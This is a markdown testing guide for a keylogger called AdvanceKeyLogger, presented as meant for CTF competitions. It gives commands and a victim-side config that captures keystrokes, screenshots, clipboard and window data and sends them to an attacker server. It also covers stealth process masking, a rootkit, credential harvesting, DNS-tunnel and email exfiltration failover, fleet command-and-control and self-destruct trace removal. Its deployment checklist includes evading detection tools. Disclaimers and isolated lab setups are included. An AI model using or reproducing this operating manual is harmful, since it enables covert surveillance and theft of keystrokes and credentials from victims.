# Safe Testing Guide for CTF KeyLogger on Mac M4

## ⚠️ Security First

This keylogger is for **CTF competitions and authorized security research only**. Never deploy on systems you don't own or without explicit permission.

## Testing Environments

### Option 1: Docker (Recommended for Quick Tests)

**Pros:**
- Quick setup (~5 minutes)
- Victim/simulator containers run on an internal no-internet network
- Dashboard/API are exposed only on host localhost ports `18000`/`18080`
- Easy cleanup
- Reproducible

**Cons:**
- Limited GUI testing
- Cannot test macOS-specific features (PyObjC audio, native APIs)

**Setup:**

```bash
# Full verification path: setup, start, health checks, simulator tests, cleanup
./scripts/verify-docker-ctf.sh

# Or run each step manually:
# 1. Build and start isolated environment
docker compose -f docker-compose.test.yml up --build

# 2. In another terminal, run tests
docker compose -f docker-compose.test.yml --profile testing run --rm test-simulator

# 3. View dashboard (from host Mac)
open http://localhost:18080
# Login: admin / testpass123

# 4. Stop and cleanup
docker compose -f docker-compose.test.yml down -v
```

### Option 2: Virtual Machines (Recommended for Full Testing)

**Pros:**
- Test all features including rootkit
- Complete OS isolation
- Snapshot/rollback capability
- Test macOS/Windows/Linux variants

**Cons:**
- Slower setup (~30 minutes)
- Requires more resources (4GB+ RAM per VM)

**Setup with UTM (Free):**

```bash
# 1. Install UTM
brew install --cask utm

# 2. Download ARM64 images
# Ubuntu: https://cdimage.ubuntu.com/releases/22.04/release/
# Debian: https://www.debian.org/distrib/netinst

# 3. Create VMs:
```

**VM Configuration:**

| VM | Role | Resources | Network |
|----|------|-----------|---------|
| VM1 | Attacker | 2GB RAM, 20GB disk | Host-only adapter |
| VM2 | Victim | 2GB RAM, 20GB disk | Host-only adapter |

**Network Setup:**
- Create **Internal Network** in UTM: `192.168.100.0/24`
- VM1 (Attacker): `192.168.100.10`
- VM2 (Victim): `192.168.100.20`
- **No internet access** - isolated

**Installation:**

```bash
# On both VMs:
sudo apt update && sudo apt install -y python3.11 python3-pip git

# On Attacker VM:
git clone <repo>
cd AdvanceKeyLogger
python3 -m venv venv && source venv/bin/activate
pip install -e ".[all,dev]"

# Generate keys
python -m server.run --generate-keys --config config/server_config.example.yaml
# Copy the public key

# Start server and dashboard
python -m server.run --config config/server_config.example.yaml --host 0.0.0.0 --port 8000 &
python -m dashboard.run --port 8080 --enable-fleet --admin-pass ctftest &

# On Victim VM:
# Create config with attacker IP
cat > config.yaml <<EOF
encryption:
  enabled: true
  mode: "e2e"
  e2e:
    server_public_key: "<PASTE_PUBLIC_KEY_HERE>"

transport:
  method: "http"
  http:
    url: "http://192.168.100.10:8000/ingest"

stealth:
  enabled: true
  level: "medium"

fleet:
  enabled: true
  agent:
    controller_url: "http://192.168.100.10:8080/api/v1/fleet"

capture:
  keyboard:
    enabled: true
  screenshot:
    enabled: true
  clipboard:
    enabled: true
  window:
    enabled: true
EOF

# Run agent
python main.py -c config.yaml
```

### Option 3: Local Host Testing (Use with Extreme Caution)

**⚠️ WARNING: This will capture YOUR OWN keystrokes and data on your Mac!**

Only use this if you understand the risks and need to test macOS-specific features.

**Safety Measures:**

```bash
# 1. Create isolated test user account
sudo dscl . -create /Users/ctftest
sudo dscl . -create /Users/ctftest UserShell /bin/bash
sudo dscl . -create /Users/ctftest RealName "CTF Test User"
sudo dscl . -create /Users/ctftest UniqueID 503
sudo dscl . -create /Users/ctftest PrimaryGroupID 20
sudo dscl . -create /Users/ctftest NFSHomeDirectory /Users/ctftest
sudo dscl . -passwd /Users/ctftest ctftest123

# 2. Switch to test user
# Log out and log in as "ctftest"

# 3. Run with minimal permissions
python main.py -c config_local.yaml --dry-run --log-level DEBUG

# 4. Monitor what it's doing
tail -f logs/agent.log

# 5. Clean up after testing
python main.py --self-destruct
```

**Disable dangerous features for local testing:**

```yaml
# config_local.yaml
stealth:
  enabled: false

rootkit:
  enabled: false

harvest:
  enabled: false  # Don't harvest real credentials

transport:
  method: "file"  # Write to local file instead of network
  file:
    output_path: "./test_output.jsonl"
```

## Test Scenarios

### 1. Basic Capture Test

```bash
# Start agent with verbose logging
python main.py -c config/test_config.yaml --log-level DEBUG

# In another terminal, generate test events
echo "Testing keyboard capture" | xdotool type --delay 100 --file -

# Check if data was captured
sqlite3 data/agent.db "SELECT * FROM events ORDER BY timestamp DESC LIMIT 10;"
```

### 2. Transport Failover Test

```bash
# Stop primary HTTP server
# Agent should failover to DNS tunnel or Email

# Monitor logs
tail -f logs/agent.log | grep "failover"
```

### 3. Encryption Test

```bash
# Capture network traffic
tcpdump -i any -w capture.pcap port 8000

# Run agent
python main.py -c config.yaml

# Verify traffic is encrypted
wireshark capture.pcap
# Should see encrypted payload, not plaintext keystrokes
```

### 4. Fleet Command Test

```bash
# From dashboard, send command to agent
curl -X POST http://localhost:18080/api/v1/fleet/command \
  -H "Content-Type: application/json" \
  -d '{
    "agent_id": "test-agent-001",
    "command": "status"
  }'

# Check agent received it
grep "command" logs/agent.log
```

### 5. Stealth Detection Test

```bash
# Run with stealth enabled
python main.py -c config_stealth.yaml

# Try to detect it
ps aux | grep python
top -p $(pgrep -f main.py)

# Check process masking
cat /proc/$(pgrep -f main.py)/cmdline
```

### 6. Stress Test

```bash
# Generate high-volume events
for i in {1..1000}; do
  echo "Test keystroke $i" | xdotool type --delay 10 --file -
done

# Monitor performance
python -m pytest tests/test_performance.py -v
```

## Automated Test Suite

```bash
# Run all tests
python -m pytest tests/ -v --tb=short

# Run specific test categories
python -m pytest tests/test_capture.py -v
python -m pytest tests/test_transport.py -v
python -m pytest tests/test_encryption.py -v
python -m pytest tests/test_stealth.py -v

# Run with coverage
python -m pytest tests/ --cov=. --cov-report=html
open htmlcov/index.html
```

## Monitoring and Debugging

### Check Agent Health

```bash
# View agent logs
tail -f logs/agent.log

# Check database size
du -h data/agent.db

# View captured events
sqlite3 data/agent.db "SELECT type, COUNT(*) FROM events GROUP BY type;"
```

### Dashboard Monitoring

```bash
# Open dashboard
open http://localhost:18080

# API endpoints:
curl http://localhost:18080/api/v1/agents                   # List agents
curl http://localhost:18080/api/v1/events?limit=50          # Recent events
curl http://localhost:18080/api/v1/statistics               # Statistics
```

## Cleanup After Testing

```bash
# Option 1: Self-destruct (removes all traces)
python main.py --self-destruct

# Option 2: Manual cleanup
rm -rf data/ logs/ *.db *.log
rm -f /tmp/agent_*.pid

# Option 3: Docker cleanup
docker compose -f docker-compose.test.yml down -v
docker system prune -a

# Option 4: VM snapshots
# In UTM, restore to pre-test snapshot
```

## Security Checklist Before Testing

- [ ] Testing environment is isolated (VM/Docker/separate user)
- [ ] No real credentials or sensitive data in test environment
- [ ] Network is scoped appropriately (Docker victim/simulator internal; server exposed only to localhost)
- [ ] Stealth and rootkit disabled (unless specifically testing those)
- [ ] Using test/example configurations only
- [ ] Have backup/snapshot to restore from
- [ ] Know how to stop and cleanup after testing
- [ ] Dashboard password is strong and changed from default
- [ ] Firewall rules prevent external access to server ports

## Troubleshooting

### Agent won't start
```bash
# Check permissions
python main.py --list-captures

# Check config
python -c "import yaml; yaml.safe_load(open('config.yaml'))"

# Run in foreground with debug
python main.py -c config.yaml --log-level DEBUG
```

### No data reaching server
```bash
# Test connectivity
curl -v http://attacker-server:8000/health

# Check encryption keys match
grep "server_public_key" config.yaml

# Check transport logs
grep "transport" logs/agent.log
```

### High CPU/Memory usage
```bash
# Check capture intervals
grep "interval" config.yaml

# Reduce screenshot frequency
# Disable mouse tracking (generates lots of events)
# Increase buffer flush interval
```

## Best Practices

1. **Always test in isolation** - Never on production systems
2. **Use snapshots** - Take VM snapshots before each test
3. **Monitor resources** - Check CPU, memory, disk usage
4. **Review logs** - Always check logs for errors
5. **Clean up** - Always cleanup after testing
6. **Document findings** - Keep notes on what works and what doesn't
7. **Version control** - Commit working configurations

## CTF Deployment Checklist

Before deploying to a CTF:

- [ ] Test all transport methods (HTTP, DNS, Email)
- [ ] Verify encryption is working
- [ ] Test stealth capabilities against common detection tools
- [ ] Ensure offline-first sync works
- [ ] Test fleet commands remotely
- [ ] Verify self-destruct mechanism
- [ ] Check payload size (if size limits apply)
- [ ] Test on target OS (Linux/Windows/macOS)
- [ ] Ensure no crashes or errors in logs
- [ ] Verify captured data is readable in dashboard

## Resources

- [Architecture Documentation](docs/architecture.md)
- [Stealth Mode Guide](docs/stealth.md)
- [Transport Configuration](docs/transport.md)
- [Fleet Management](docs/fleet-management.md)

---

**Remember:** This is for **authorized testing only**. Always get permission before deploying.
